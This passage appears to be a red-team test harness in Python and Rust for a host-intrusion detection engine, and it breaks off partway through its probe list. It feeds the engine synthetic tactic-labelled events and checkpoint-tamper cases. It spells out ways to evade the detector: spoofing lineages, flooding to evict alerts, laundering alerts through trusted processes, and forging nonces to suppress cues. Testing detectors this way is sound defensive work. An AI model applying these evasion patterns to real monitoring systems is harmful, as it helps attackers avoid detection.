#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Red-Team Auditor — HearthMesh v2 (Session 14) Round 1 Law 4 Wargame.

Strictly READ-ONLY over HearthAV/. Executes 44 brand-new adversarial & minimal-pair
benign-twin probes (31 adversarial + 13 benign twins/boundaries) against BOTH:
  - Live Python (`HearthAV/src/monitoring/hearth_mesh*.py`, `audit_policy/core_alerts.py`)
  - Live compiled `--release` Rust (`HearthAV/core/crates/hearth-fusion` inside
    `--network none hearthav-lab:phase3`, mounting `$HOME/.cargo` read-only at
    `/opt/cargo_cache` and `HearthAV/core` read-only at `/work/core`)

Proves 0 SHA-256 overlap against:
  - `research/hearthmesh_v2/corpus/hm2_corpus.json` (42 scenarios)
  - `research/hearthmesh_v1/corpus/mesh_corpus.py` (26 scenarios)
  - `research/hearthmesh_v1/redteam/*.json` (prior red-team digests)

All fixtures are 100% benign synthetic (RFC 2606 *.example, RFC 5737 TEST-NET, mock keys).
"""

from __future__ import annotations

import hashlib
import hmac
import json
import math
import os
from pathlib import Path
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time
from typing import Any

REDTEAM_DIR = Path(__file__).resolve().parent
REPO_ROOT = REDTEAM_DIR.parents[2]
HEARTH_SRC = REPO_ROOT / "HearthAV" / "src"
for sub in sorted(HEARTH_SRC.iterdir()):
    if sub.is_dir():
        p = str(sub)
        if p not in sys.path:
            sys.path.insert(0, p)

import core_alerts  # noqa: E402
from hearth_mesh import (  # noqa: E402
    HearthMeshEngine,
    MeshObservation,
    PowerTelemetry,
    emit_hearthshell_intent,
    observation_from_alert,
)
from hearth_mesh_bridge import (  # noqa: E402
    encode_checkpoint_envelope,
    safe_read_checkpoint,
    verify_and_decode_checkpoint,
)
from hearth_mesh_rules import (  # noqa: E402
    CHECKPOINT_MAGIC,
    CHECKPOINT_MAX_BYTES,
    CHECKPOINT_VERSION,
    CUE_DEEP_PROBE,
    CUE_IMMUNE_PRE_SHADOW,
    CUE_MEM_INSPECT,
    TAINT_IO_URING,
    compute_evsi_cue,
    cue_mi_factor,
    shadow_price_lambda,
)

SECOND = 1_000_000_000
HOUR = 3600 * SECOND
CANARY = "HEARTH_RT_CANARY_8f2a9c"
RUST_IMAGE = "hearthav-lab:phase3"
BASE_TS = 40_000 * SECOND  # far from hm2 corpus timestamps

# ---------------------------------------------------------------------------
# Rust runner source compiled offline against live HearthAV/core:ro
# ---------------------------------------------------------------------------
RUST_MAIN = r'''
use hearth_fusion::mesh::checkpoint::{CHECKPOINT_HEADER_LEN, CHECKPOINT_MAC_LEN, CHECKPOINT_MAGIC};
use hearth_fusion::mesh::{
    compute_evsi, lambda_eff, BenignRole, CueKind, EdgeKind, MeshEngine, MeshMode,
    MeshObservation, MeshPower, Plane, PowerTelemetry, Tactic, TAINT_IO_URING,
};
use serde_json::{json, Value};
use std::collections::BTreeMap;
use std::fs;
use std::time::Instant;

const SECOND: u64 = 1_000_000_000;
const HOUR: u64 = 3600 * SECOND;
const BASE_TS: u64 = 40_000 * SECOND;

fn parse_plane(s: &str) -> Plane {
    match s {
        "static" => Plane::Static,
        "kernel" => Plane::Kernel,
        "memory" => Plane::Memory,
        "network" => Plane::Network,
        "deception" => Plane::Deception,
        "intent" => Plane::Intent,
        "immune" => Plane::Immune,
        "integrity" => Plane::Integrity,
        _ => Plane::Kernel,
    }
}

fn parse_tactic(s: &str) -> Tactic {
    match s {
        "recon" => Tactic::Recon,
        "initial_access" => Tactic::InitialAccess,
        "execution" => Tactic::Execution,
        "persistence" => Tactic::Persistence,
        "priv_esc" => Tactic::PrivEsc,
        "defense_evasion" => Tactic::DefenseEvasion,
        "credential" => Tactic::Credential,
        "lateral" => Tactic::Lateral,
        "exfil_c2" => Tactic::ExfilC2,
        "impact" => Tactic::Impact,
        _ => Tactic::Execution,
    }
}

fn parse_edge(s: &str) -> EdgeKind {
    match s {
        "file_write" => EdgeKind::FileWrite,
        "file_read" => EdgeKind::FileRead,
        "clipboard" => EdgeKind::Clipboard,
        "clipboard_exec" => EdgeKind::ClipboardExec,
        "inbound_srv" => EdgeKind::InboundSrv,
        "spawn" => EdgeKind::Spawn,
        _ => EdgeKind::None,
    }
}

fn parse_role(s: &str) -> BenignRole {
    match s {
        "build" => BenignRole::Build,
        "browser" => BenignRole::Browser,
        "backup" => BenignRole::Backup,
        "pkg" => BenignRole::Pkg,
        "gaming" => BenignRole::Gaming,
        "ide" => BenignRole::Ide,
        "server" => BenignRole::Server,
        "pwdmgr" => BenignRole::PwdMgr,
        "container" => BenignRole::Container,
        "esys" => BenignRole::Esys,
        _ => BenignRole::None,
    }
}

fn parse_mode(s: &str) -> MeshMode {
    match s {
        "off" => MeshMode::Off,
        "shadow" => MeshMode::Shadow,
        "strict" => MeshMode::Strict,
        _ => MeshMode::Adaptive,
    }
}

fn parse_f64_ext(v: &Value, default: f64) -> f64 {
    if let Some(s) = v.as_str() {
        return match s {
            "NaN" => f64::NAN,
            "Inf" => f64::INFINITY,
            "-Inf" => f64::NEG_INFINITY,
            _ => default,
        };
    }
    v.as_f64().unwrap_or(default)
}

fn parse_obs(v: &Value) -> MeshObservation {
    MeshObservation {
        ts_ns: v["ts_ns"].as_u64().unwrap_or(0),
        plane: parse_plane(v["plane"].as_str().unwrap_or("kernel")),
        tactic: parse_tactic(v["tactic"].as_str().unwrap_or("execution")),
        e_value: parse_f64_ext(&v["e_value"], 1.0),
        pid: v["pid"].as_u64().unwrap_or(0) as u32,
        start_ns: v["start_ns"].as_u64().unwrap_or(0),
        lineage_id: v["lineage_id"].as_u64().unwrap_or(0),
        artifact_ino: v["artifact_ino"].as_u64().unwrap_or(0),
        peer_hash: v["peer_hash"].as_u64().unwrap_or(0),
        cause_key: v["cause_key"].as_u64().unwrap_or(0),
        edge_kind: parse_edge(v["edge_kind"].as_str().unwrap_or("")),
        target_lineage: v["target_lineage"].as_u64().unwrap_or(0),
        benign_role: parse_role(v["benign_role"].as_str().unwrap_or("")),
        hard_invariant: v["hard_invariant"].as_bool().unwrap_or(false),
        verified_trap: v["verified_trap"].as_bool().unwrap_or(false),
        cue_seq: v["cue_nonce"].as_u64().unwrap_or(0),
        independent_physical: v["independent_physical"].as_bool().unwrap_or(true),
        telemetry_loss: v["telemetry_loss"].as_bool().unwrap_or(false),
        epistemic_u: parse_f64_ext(&v["epistemic_u"], -1.0),
        delta_u_exp: parse_f64_ext(&v["delta_u_exp"], -1.0),
        dissonance: parse_f64_ext(&v["dissonance"], 0.0),
        session_key: v["session_key"].as_u64().unwrap_or(0),
        taint_flags: v["taint_flags"].as_u64().unwrap_or(0) as u32,
        out_of_envelope: v["out_of_envelope"].as_bool().unwrap_or(false),
    }
}

fn run_replay(spec: &Value) -> Value {
    let mode = parse_mode(spec["mode"].as_str().unwrap_or("adaptive"));
    let power = if spec["power"].as_str().unwrap_or("battery") == "ac" {
        MeshPower::AcPower
    } else {
        MeshPower::Battery
    };
    let mut eng = MeshEngine::new(mode, power);
    if let Some(tel) = spec.get("telemetry") {
        eng.set_power_telemetry(PowerTelemetry {
            on_ac: tel["on_ac"].as_bool().unwrap_or(matches!(power, MeshPower::AcPower)),
            soc_frac: parse_f64_ext(&tel["soc_frac"], 0.80),
            cpu_temp_c: parse_f64_ext(&tel["cpu_temp_c"], 45.0),
            nvme_temp_c: parse_f64_ext(&tel["nvme_temp_c"], 38.0),
            c0_piggyback: tel["c0_piggyback"].as_bool().unwrap_or(false),
        });
    }
    if let Some(reg) = spec.get("exec_roles").and_then(|v| v.as_array()) {
        for r in reg {
            eng.register_exec_role(
                r["pid"].as_u64().unwrap_or(0) as u32,
                r["start_ns"].as_u64().unwrap_or(0),
                r["path"].as_str().unwrap_or(""),
            );
        }
    }
    let untrusted = spec["use_untrusted"].as_bool().unwrap_or(false);
    let mut max_level = 0u8;
    let mut last_level = 0u8;
    let mut last_rule = "mesh.none";
    let mut last_log_e = 0.0_f64;
    let mut max_log_e = 0.0_f64;
    let mut all_cues: Vec<String> = Vec::new();
    let mut last_cues: Vec<String> = Vec::new();
    let mut any_non_finite = false;
    let mut last_skipped = false;
    if let Some(events) = spec["events"].as_array() {
        for ev in events {
            let obs = parse_obs(ev);
            let v = if untrusted {
                eng.ingest_untrusted_observation(&obs)
            } else {
                eng.ingest(&obs)
            };
            if !v.log_e_total.is_finite() {
                any_non_finite = true;
            }
            if v.response_level > max_level {
                max_level = v.response_level;
            }
            if v.log_e_total > max_log_e {
                max_log_e = v.log_e_total;
            }
            last_level = v.response_level;
            last_rule = v.rule_id;
            last_log_e = v.log_e_total;
            last_skipped = v.skipped_fastpath;
            last_cues = v.cues.iter().map(|c| c.kind.as_str().to_string()).collect();
            for c in &v.cues {
                all_cues.push(c.kind.as_str().to_string());
            }
        }
    }
    all_cues.sort();
    last_cues.sort();
    json!({
        "max_level": max_level,
        "last_level": last_level,
        "last_rule": last_rule,
        "last_log_e": (last_log_e * 10000.0).round() / 10000.0,
        "max_log_e": (max_log_e * 10000.0).round() / 10000.0,
        "all_cues": all_cues,
        "last_cues": last_cues,
        "non_finite": any_non_finite,
        "last_skipped": last_skipped,
        "learning_frozen": eng.learning_frozen(),
    })
}

fn sha256_simple(data: &[u8]) -> [u8; 32] {
    // Re-use HMAC with standard crate? checkpoint::hmac_sha256 is pub(crate),
    // so compute via export/import check using our own key test.
    let _ = data;
    [0u8; 32]
}

fn run_special_probes() -> Value {
    let mut out = BTreeMap::new();

    // RT2_15: Calibrator poison clamp
    {
        let mut eng = MeshEngine::new(MeshMode::Adaptive, MeshPower::Battery);
        for i in 0..10_000u64 {
            eng.record_benign_feedback(3, BASE_TS + i);
        }
        let min_m = eng.rule_multiplier(3);
        for i in 0..10_000u64 {
            eng.record_confirmed_tp(3, BASE_TS + 20_000 + i);
        }
        let max_m = eng.rule_multiplier(3);
        out.insert("RT2_15_CALIBRATOR_POISON_CLAMP", json!({
            "min_mult": min_m,
            "max_mult": max_m,
            "pass": (min_m >= 0.85 && min_m <= 0.851) && (max_m <= 1.15 && max_m >= 1.149),
        }));
    }

    // RT2_16: Calibrator frozen no-op + R5 hard_integrity non-resumable
    {
        let mut eng = MeshEngine::new(MeshMode::Adaptive, MeshPower::Battery);
        let before = eng.rule_multiplier(7);
        let _ = eng.ingest(&MeshObservation {
            ts_ns: BASE_TS,
            telemetry_loss: true,
            ..MeshObservation::default()
        });
        let frozen_after_loss = eng.learning_frozen();
        for i in 0..50u64 {
            eng.record_benign_feedback(7, BASE_TS + i + 1);
            eng.record_confirmed_tp(7, BASE_TS + i + 100);
        }
        let during_loss = eng.rule_multiplier(7);
        eng.resume_learning();
        let resumed_after_loss = !eng.learning_frozen();
        let _ = eng.ingest(&MeshObservation {
            ts_ns: BASE_TS + 200 * SECOND,
            plane: Plane::Integrity,
            tactic: Tactic::PrivEsc,
            e_value: 15.0,
            pid: 9901,
            start_ns: 9901,
            lineage_id: 9901,
            hard_invariant: true,
            ..MeshObservation::default()
        });
        eng.resume_learning();
        let stuck_frozen_after_r5 = eng.learning_frozen();
        out.insert("RT2_16_CALIBRATOR_FROZEN_NOOP", json!({
            "before": before,
            "during_loss": during_loss,
            "frozen_after_loss": frozen_after_loss,
            "resumed_after_loss": resumed_after_loss,
            "stuck_frozen_after_r5": stuck_frozen_after_r5,
            "pass": before == during_loss && frozen_after_loss && resumed_after_loss && stuck_frozen_after_r5,
        }));
    }

    // RT2_23: Bogus CPU temp 65261.85
    {
        let tel_bogus = PowerTelemetry {
            on_ac: false,
            soc_frac: 0.80,
            cpu_temp_c: 65261.85,
            nvme_temp_c: 38.0,
            c0_piggyback: false,
        };
        let tel_normal = PowerTelemetry::for_power(MeshPower::Battery);
        let lam_bogus = lambda_eff(tel_bogus, false);
        let lam_normal = lambda_eff(tel_normal, false);
        out.insert("RT2_23_EVSI_BOGUS_TEMP_65261", json!({
            "lambda_bogus": (lam_bogus * 10000.0).round() / 10000.0,
            "lambda_normal": (lam_normal * 10000.0).round() / 10000.0,
            "clamped_to_hot": lam_bogus > lam_normal + 0.5,
        }));
    }

    // RT2_24: Bogus soc / NaN / Inf / negative inputs
    {
        let t1 = PowerTelemetry { on_ac: false, soc_frac: -5.0, cpu_temp_c: f64::NAN, nvme_temp_c: f64::INFINITY, c0_piggyback: false };
        let t2 = PowerTelemetry { on_ac: false, soc_frac: 99.0, cpu_temp_c: -10.0, nvme_temp_c: 250.0, c0_piggyback: false };
        let l1 = lambda_eff(t1, false);
        let l2 = lambda_eff(t2, false);
        let v_nan = compute_evsi(CueKind::DeepProbe, f64::NAN, 0, f64::INFINITY, f64::NAN, f64::INFINITY, -3.0, Tactic::Execution, Plane::Static, t1, false);
        out.insert("RT2_24_EVSI_BOGUS_SOC_NEG_AND_99", json!({
            "lam_neg_soc": (l1 * 10000.0).round() / 10000.0,
            "lam_huge_soc": (l2 * 10000.0).round() / 10000.0,
            "evsi_nan_input": (v_nan * 10000.0).round() / 10000.0,
            "all_finite": l1.is_finite() && l2.is_finite() && v_nan.is_finite(),
        }));
    }

    // RT2_25: cue_mi_factor & novelty drift
    {
        let t_bat = PowerTelemetry::for_power(MeshPower::Battery);
        let e_imm_de2 = compute_evsi(CueKind::ImmunePreShadow, 2.0, 0, 4.0, 0.5, 0.5, 0.0, Tactic::DefenseEvasion, Plane::Kernel, t_bat, false);
        let e_mem_imm2 = compute_evsi(CueKind::MemInspect, 2.0, 0, 4.0, 0.5, 0.5, 0.0, Tactic::Execution, Plane::Immune, t_bat, false);
        let e_dp_net2 = compute_evsi(CueKind::DeepProbe, 2.0, 0, 4.0, 0.6, 0.6, 0.0, Tactic::Execution, Plane::Network, t_bat, false);
        let e_dp_act = compute_evsi(CueKind::DeepProbe, 2.0, Plane::Static.bit(), 4.0, 0.6, 0.6, 0.0, Tactic::Execution, Plane::Static, t_bat, false);
        out.insert("RT2_25_EVSI_MI_FACTOR_DRIFT", json!({
            "immune_pre_shadow_defense_evasion": (e_imm_de2 * 10000.0).round() / 10000.0,
            "mem_inspect_from_immune": (e_mem_imm2 * 10000.0).round() / 10000.0,
            "deep_probe_from_network": (e_dp_net2 * 10000.0).round() / 10000.0,
            "deep_probe_static_active": (e_dp_act * 10000.0).round() / 10000.0,
        }));
    }

    // RT2_37: Forged cue_seq suppression
    {
        let mut eng = MeshEngine::new(MeshMode::Adaptive, MeshPower::Battery);
        let v1 = eng.ingest(&MeshObservation {
            ts_ns: BASE_TS,
            plane: Plane::Static,
            tactic: Tactic::Execution,
            e_value: 3.4,
            pid: 9370,
            start_ns: 9370,
            lineage_id: 9370,
            cause_key: 937001,
            epistemic_u: 0.7,
            delta_u_exp: 0.7,
            ..MeshObservation::default()
        });
        let real_seq = v1.cues.first().map(|c| c.cue_seq).unwrap_or(0);
        let v_forged = eng.ingest(&MeshObservation {
            ts_ns: BASE_TS + 20 * SECOND,
            plane: Plane::Kernel,
            tactic: Tactic::Execution,
            e_value: 3.6,
            pid: 9371,
            start_ns: 9371,
            lineage_id: 9371,
            cause_key: 937002,
            cue_seq: 987654,
            epistemic_u: 0.7,
            delta_u_exp: 0.7,
            ..MeshObservation::default()
        });
        let v_real = eng.ingest(&MeshObservation {
            ts_ns: BASE_TS + 40 * SECOND,
            plane: Plane::Kernel,
            tactic: Tactic::Execution,
            e_value: 3.6,
            pid: 9372,
            start_ns: 9372,
            lineage_id: 9372,
            cause_key: 937003,
            cue_seq: real_seq,
            epistemic_u: 0.7,
            delta_u_exp: 0.7,
            ..MeshObservation::default()
        });
        out.insert("RT2_37_FORGED_CUE_NONCE_SUPPRESS", json!({
            "real_seq": real_seq,
            "forged_emitted_cues": v_forged.cues.len(),
            "real_seq_emitted_cues": v_real.cues.len(),
            "pass": !v_forged.cues.is_empty() && v_real.cues.is_empty(),
        }));
    }

    // RT2_40: Rust HMAC-SHA256 checkpoint tamper suite
    {
        let mut eng = MeshEngine::new(MeshMode::Adaptive, MeshPower::Battery);
        eng.register_exec_role(1050, 1050, "/usr/bin/gnome-shell");
        let _ = eng.ingest(&MeshObservation {
            ts_ns: BASE_TS,
            plane: Plane::Kernel,
            tactic: Tactic::Credential,
            e_value: 4.5,
            pid: 1050,
            start_ns: 1050,
            lineage_id: 1050,
            cause_key: 4001,
            ..MeshObservation::default()
        });
        let _ = eng.ingest(&MeshObservation {
            ts_ns: BASE_TS + SECOND,
            plane: Plane::Network,
            tactic: Tactic::ExfilC2,
            e_value: 4.5,
            pid: 9400,
            start_ns: 9400,
            lineage_id: 9400,
            session_key: 0x4040,
            cause_key: 4002,
            ..MeshObservation::default()
        });
        let key = b"hm2-redteam-mock-key-32-bytes-ok";
        let blob = eng.export_checkpoint(key, 100, BASE_TS + 2 * SECOND).expect("export ok");

        let mut flip_hdr = blob.clone();
        flip_hdr[12] ^= 0x01;
        let mut bad_ver = blob.clone();
        bad_ver[8..12].copy_from_slice(&1u32.to_le_bytes());
        let mut bad_magic = blob.clone();
        bad_magic[0..8].copy_from_slice(b"HMESHV1\0");
        let trunc = blob[..blob.len() - 1].to_vec();
        let mut trailing = blob.clone();
        trailing.push(0x00);
        let oversized = vec![0u8; 32_769];

        let short_key = b"x";
        let short_export_ok = eng.export_checkpoint(short_key, 0, BASE_TS).is_ok();
        let short_import_ok = if short_export_ok {
            let sb = eng.export_checkpoint(short_key, 0, BASE_TS).unwrap();
            let mut e2 = MeshEngine::new(MeshMode::Adaptive, MeshPower::Battery);
            e2.import_checkpoint(&sb, short_key, BASE_TS + 100).is_ok()
        } else {
            false
        };

        let canary_bytes = b"HEARTH_RT_CANARY_8f2a9c";
        let has_canary = blob.windows(canary_bytes.len()).any(|w| w == canary_bytes);

        let mut imp = MeshEngine::new(MeshMode::Adaptive, MeshPower::Battery);
        let res_ok = imp.import_checkpoint(&blob, key, BASE_TS + 5 * SECOND).is_ok();
        // Check if esys_protected survived checkpoint import for non-pid=1 gnome-shell (pid=1050)
        let v_esys_post = imp.ingest(&MeshObservation {
            ts_ns: BASE_TS + 6 * SECOND,
            plane: Plane::Network,
            tactic: Tactic::ExfilC2,
            e_value: 5.5,
            pid: 1050,
            start_ns: 1050,
            lineage_id: 1050,
            cause_key: 4003,
            ..MeshObservation::default()
        });
        let esys_lost_after_import = v_esys_post.response_level >= 3;

        let mut chk = |b: &[u8], k: &[u8]| {
            let mut e = MeshEngine::new(MeshMode::Adaptive, MeshPower::Battery);
            e.import_checkpoint(b, k, BASE_TS + 10 * SECOND).is_ok()
        };
        let header_ok = blob.len() >= CHECKPOINT_HEADER_LEN + CHECKPOINT_MAC_LEN && &blob[..8] == CHECKPOINT_MAGIC.as_slice();
        out.insert("RT2_40_CHECKPOINT_TAMPER_SUITE", json!({
            "blob_len": blob.len(),
            "header_ok": header_ok,
            "valid_import_ok": res_ok,
            "flip_hdr_rejected": !chk(&flip_hdr, key),
            "bad_ver_rejected": !chk(&bad_ver, key),
            "bad_magic_rejected": !chk(&bad_magic, key),
            "trunc_rejected": !chk(&trunc, key),
            "trailing_rejected": !chk(&trailing, key),
            "wrong_key_rejected": !chk(&blob, b"wrong-key-32-bytes-0000000000000"),
            "empty_key_rejected": !chk(&blob, b""),
            "oversized_rejected": !chk(&oversized, key),
            "short_1byte_key_accepted": short_export_ok && short_import_ok,
            "canary_absent": !has_canary,
            "esys_lost_after_import": esys_lost_after_import,
            "esys_post_level": v_esys_post.response_level,
            "esys_post_rule": v_esys_post.rule_id,
        }));
    }

    // RT2_42 extra: Off mode & adaptive -> off -> adaptive cluster clearing
    {
        let mut eng = MeshEngine::new(MeshMode::Adaptive, MeshPower::Battery);
        let _ = eng.ingest(&MeshObservation {
            ts_ns: BASE_TS, plane: Plane::Kernel, tactic: Tactic::Credential, e_value: 4.5,
            pid: 9421, start_ns: 9421, lineage_id: 9421, session_key: 0x4242, cause_key: 4201,
            ..MeshObservation::default()
        });
        eng.set_mode(MeshMode::Off);
        eng.set_mode(MeshMode::Adaptive);
        let v_after = eng.ingest(&MeshObservation {
            ts_ns: BASE_TS + SECOND, plane: Plane::Network, tactic: Tactic::ExfilC2, e_value: 4.5,
            pid: 9422, start_ns: 9422, lineage_id: 9422, session_key: 0x4242, cause_key: 4202,
            ..MeshObservation::default()
        });
        out.insert("RT2_42_CLUSTER_CLEAR_ON_OFF", json!({
            "level_after_off_cycle": v_after.response_level,
            "rule_after_off_cycle": v_after.rule_id,
            "cluster_cleared": v_after.response_level < 3,
        }));
    }

    // RT2_44: 5,000-event mixed storm stress latency (Battery)
    {
        let mut eng = MeshEngine::new(MeshMode::Adaptive, MeshPower::Battery);
        let mut durs: Vec<u64> = Vec::with_capacity(5000);
        let mut cues_total = 0u64;
        for i in 0..5000u64 {
            let plane = match i % 5 {
                0 => Plane::Static,
                1 => Plane::Kernel,
                2 => Plane::Network,
                3 => Plane::Memory,
                _ => Plane::Deception,
            };
            let tactic = match i % 4 {
                0 => Tactic::Execution,
                1 => Tactic::Credential,
                2 => Tactic::ExfilC2,
                _ => Tactic::Persistence,
            };
            let obs = MeshObservation {
                ts_ns: BASE_TS + i * 2_000_000,
                plane,
                tactic,
                e_value: 1.5 + ((i % 7) as f64) * 0.6,
                pid: 10000 + (i % 64) as u32,
                start_ns: 10000 + (i % 64),
                lineage_id: 20000 + (i % 32),
                cause_key: 500_000 + i,
                session_key: 0x5000 + (i % 8),
                epistemic_u: 0.4,
                delta_u_exp: 0.4,
                ..MeshObservation::default()
            };
            let t0 = Instant::now();
            let v = eng.ingest(&obs);
            durs.push(t0.elapsed().as_nanos() as u64);
            cues_total += v.cues.len() as u64;
        }
        durs.sort_unstable();
        let p50 = durs[2500];
        let p99 = durs[4950];
        let mem = MeshEngine::fixed_memory_bytes();
        out.insert("RT2_44_STRESS_5000_LATENCY_AND_DOS", json!({
            "p50_ns": p50,
            "p99_ns": p99,
            "p99_us": (p99 as f64) / 1000.0,
            "cues_emitted": cues_total,
            "fixed_memory_bytes": mem,
            "within_ram_budget": mem <= 655_360,
            "within_p99_50us": p99 <= 50_000,
        }));
    }

    Value::Object(out.into_iter().map(|(k, v)| (k.to_string(), v)).collect())
}

fn main() {
    let raw = fs::read_to_string("/work/rt/probes.json").expect("read probes.json");
    let probes: Vec<Value> = serde_json::from_str(&raw).expect("parse probes.json");
    let mut results = serde_json::Map::new();
    for p in &probes {
        let id = p["id"].as_str().unwrap_or("");
        results.insert(id.to_string(), run_replay(p));
    }
    let specials = run_special_probes();
    let payload = json!({
        "fixed_memory_bytes": MeshEngine::fixed_memory_bytes(),
        "replays": results,
        "specials": specials,
    });
    println!("{}", serde_json::to_string(&payload).unwrap());
}
'''


def ev(
    dt_s: float,
    plane: str,
    tactic: str,
    e_value: float | str,
    *,
    pid: int = 9001,
    start_ns: int | None = None,
    lineage_id: int | None = None,
    artifact_ino: int = 0,
    peer_hash: int = 0,
    cause_key: int = 0,
    edge_kind: str = "",
    target_lineage: int = 0,
    benign_role: str = "",
    hard_invariant: bool = False,
    verified_trap: bool = False,
    cue_nonce: int = 0,
    independent_physical: bool = True,
    telemetry_loss: bool = False,
    epistemic_u: float | str = -1.0,
    delta_u_exp: float | str = -1.0,
    dissonance: float | str = 0.0,
    session_key: int = 0,
    taint_flags: int = 0,
    out_of_envelope: bool = False,
) -> dict[str, Any]:
    s_ns = pid if start_ns is None else start_ns
    l_id = pid if lineage_id is None else lineage_id
    return {
        "ts_ns": int(BASE_TS + dt_s * SECOND),
        "plane": plane,
        "tactic": tactic,
        "e_value": e_value,
        "pid": pid,
        "start_ns": s_ns,
        "lineage_id": l_id,
        "artifact_ino": artifact_ino,
        "peer_hash": peer_hash,
        "cause_key": cause_key,
        "edge_kind": edge_kind,
        "target_lineage": target_lineage,
        "benign_role": benign_role,
        "hard_invariant": hard_invariant,
        "verified_trap": verified_trap,
        "cue_nonce": cue_nonce,
        "independent_physical": independent_physical,
        "telemetry_loss": telemetry_loss,
        "epistemic_u": epistemic_u,
        "delta_u_exp": delta_u_exp,
        "dissonance": dissonance,
        "session_key": session_key,
        "taint_flags": taint_flags,
        "out_of_envelope": out_of_envelope,
    }


def _parse_f(v: Any, default: float) -> float:
    if isinstance(v, str):
        return {"NaN": float("nan"), "Inf": float("inf"), "-Inf": float("-inf")}.get(v, default)
    return float(v)


def _digest_probe(probe: dict[str, Any]) -> str:
    canon = json.dumps(probe, sort_keys=True, separators=(",", ":"))
    return hashlib.sha256(canon.encode("utf-8")).hexdigest()


def build_replay_probes() -> list[dict[str, Any]]:
    probes: list[dict[str, Any]] = []

    # --- Category 1: SessionCluster ---
    probes.append({
        "id": "RT2_01_CLUSTER_SINGLE_PID_SPOOF",
        "kind": "adv",
        "surface": "SessionCluster",
        "mode": "adaptive",
        "power": "battery",
        "expect": "max_level <= 2 (single PID must not trigger cluster R3)",
        "events": [
            ev(0, "kernel", "credential", 2.8, pid=9101, cause_key=810101, session_key=0xA101),
            ev(1, "static", "persistence", 2.8, pid=9101, cause_key=810102, session_key=0xA101),
            ev(2, "network", "exfil_c2", 2.8, pid=9101, cause_key=810103, session_key=0xA101),
            ev(3, "deception", "impact", 2.8, pid=9101, cause_key=810104, session_key=0xA101),
        ],
    })
    # Note: RT2_01 uses 4 planes on SAME entity so OP-eFuse itself would trigger R3!
    # Fix to isolate cluster: vary lineage_id while keeping pid constant (single PID spoofing multiple lineages!).
    probes[-1]["events"] = [
        ev(0, "kernel", "credential", 3.5, pid=9101, lineage_id=910101, cause_key=810101, session_key=0xA101),
        ev(1, "static", "persistence", 3.5, pid=9101, lineage_id=910102, cause_key=810102, session_key=0xA101),
        ev(2, "network", "exfil_c2", 3.5, pid=9101, lineage_id=910103, cause_key=810103, session_key=0xA101),
        ev(3, "deception", "impact", 3.5, pid=9101, lineage_id=910104, cause_key=810104, session_key=0xA101),
    ]
    # Also ensure start_ns distinct so pid_index_cold doesn't fuse them into one entity!
    for i, e in enumerate(probes[-1]["events"]):
        e["start_ns"] = 910100 + i

    # RT2_02: Flood 70 dummy sessions (2 PIDs, 1 plane each = promotes hot in Rust!) trying to evict latched swarm 0xA102
    ev2 = [
        ev(0, "kernel", "credential", 4.5, pid=9121, cause_key=810201, session_key=0xA102),
        ev(1, "network", "exfil_c2", 4.5, pid=9122, cause_key=810202, session_key=0xA102),
    ]
    for d in range(70):
        sk = 0xF000 + d
        ev2.append(ev(2 + d * 0.1, "kernel", "credential", 2.5, pid=12000 + d * 2, cause_key=820000 + d * 2, session_key=sk))
        ev2.append(ev(2.05 + d * 0.1, "static", "persistence", 2.5, pid=12001 + d * 2, cause_key=820001 + d * 2, session_key=sk))
    ev2.append(ev(20, "static", "persistence", 3.0, pid=9123, cause_key=810203, session_key=0xA102))
    probes.append({
        "id": "RT2_02_CLUSTER_HOT_FLOOD_EVICTION",
        "kind": "adv",
        "surface": "SessionCluster",
        "mode": "adaptive",
        "power": "battery",
        "expect": "latched swarm 0xA102 must survive 70 dummy hot clusters -> last_level >= 3",
        "events": ev2,
    })

    # RT2_03: E_sys sibling laundering (gnome-shell pid=1050 shares session_key with attacker child)
    probes.append({
        "id": "RT2_03_CLUSTER_ESYS_SIBLING_LAUNDER",
        "kind": "adv",
        "surface": "SessionCluster",
        "mode": "adaptive",
        "power": "battery",
        "exec_roles": [{"pid": 1050, "start_ns": 1050, "path": "/usr/bin/gnome-shell"}],
        "expect": "esys_protected parent should NOT launder into cluster to push single child alert to R3",
        "events": [
            ev(0, "kernel", "credential", 5.0, pid=1050, cause_key=810301, session_key=0xA103),
            ev(1, "network", "exfil_c2", 5.0, pid=9103, cause_key=810302, session_key=0xA103),
        ],
    })

    # RT2_04: PID 1 sibling laundering
    probes.append({
        "id": "RT2_04_CLUSTER_PID1_SIBLING_LAUNDER",
        "kind": "adv",
        "surface": "SessionCluster",
        "mode": "adaptive",
        "power": "battery",
        "expect": "pid=1 must NOT project into SessionCluster to launder attacker child to R3",
        "events": [
            ev(0, "kernel", "credential", 5.0, pid=1, cause_key=810401, session_key=0xA104),
            ev(1, "network", "exfil_c2", 5.0, pid=9104, cause_key=810402, session_key=0xA104),
        ],
    })

    # RT2_05: Cross-PID cause_key reuse (same alert across 4 children)
    probes.append({
        "id": "RT2_05_CLUSTER_CROSS_PID_CAUSE_REUSE",
        "kind": "adv",
        "surface": "SessionCluster",
        "mode": "adaptive",
        "power": "battery",
        "expect": "same cause_key across 4 PIDs must dedup to 1 slot (max_level <= 2)",
        "events": [
            ev(0, "kernel", "credential", 4.5, pid=9151, cause_key=0xC401, session_key=0xA105),
            ev(1, "network", "exfil_c2", 4.5, pid=9152, cause_key=0xC401, session_key=0xA105),
            ev(2, "static", "persistence", 4.5, pid=9153, cause_key=0xC401, session_key=0xA105),
            ev(3, "deception", "impact", 4.5, pid=9154, cause_key=0xC401, session_key=0xA105),
        ],
    })

    # RT2_06: cause_key refresh/ownership hijack across PIDs after slight decay
    probes.append({
        "id": "RT2_06_CLUSTER_CAUSE_REFRESH_HIJACK",
        "kind": "adv",
        "surface": "SessionCluster",
        "mode": "adaptive",
        "power": "battery",
        "expect": "stale cause_key replayed at same e=3.0 after 1h should NOT refresh TTL into new R3",
        "events": [
            ev(0, "kernel", "credential", 3.0, pid=9161, cause_key=0xC402, session_key=0xA106),
            ev(3600, "kernel", "credential", 3.0, pid=9162, cause_key=0xC402, session_key=0xA106),
            ev(86000, "network", "exfil_c2", 5.5, pid=9163, cause_key=0xC403, session_key=0xA106),
        ],
    })

    # RT2_07: 24h boundary decay (T+23.9h vs T+24.1h)
    probes.append({
        "id": "RT2_07_CLUSTER_24H_BOUNDARY_DECAY_EXPIRED",
        "kind": "adv",
        "surface": "SessionCluster",
        "mode": "adaptive",
        "power": "battery",
        "expect": "T+24.1h event must NOT fuse with expired T=0 event (last_level <= 2)",
        "events": [
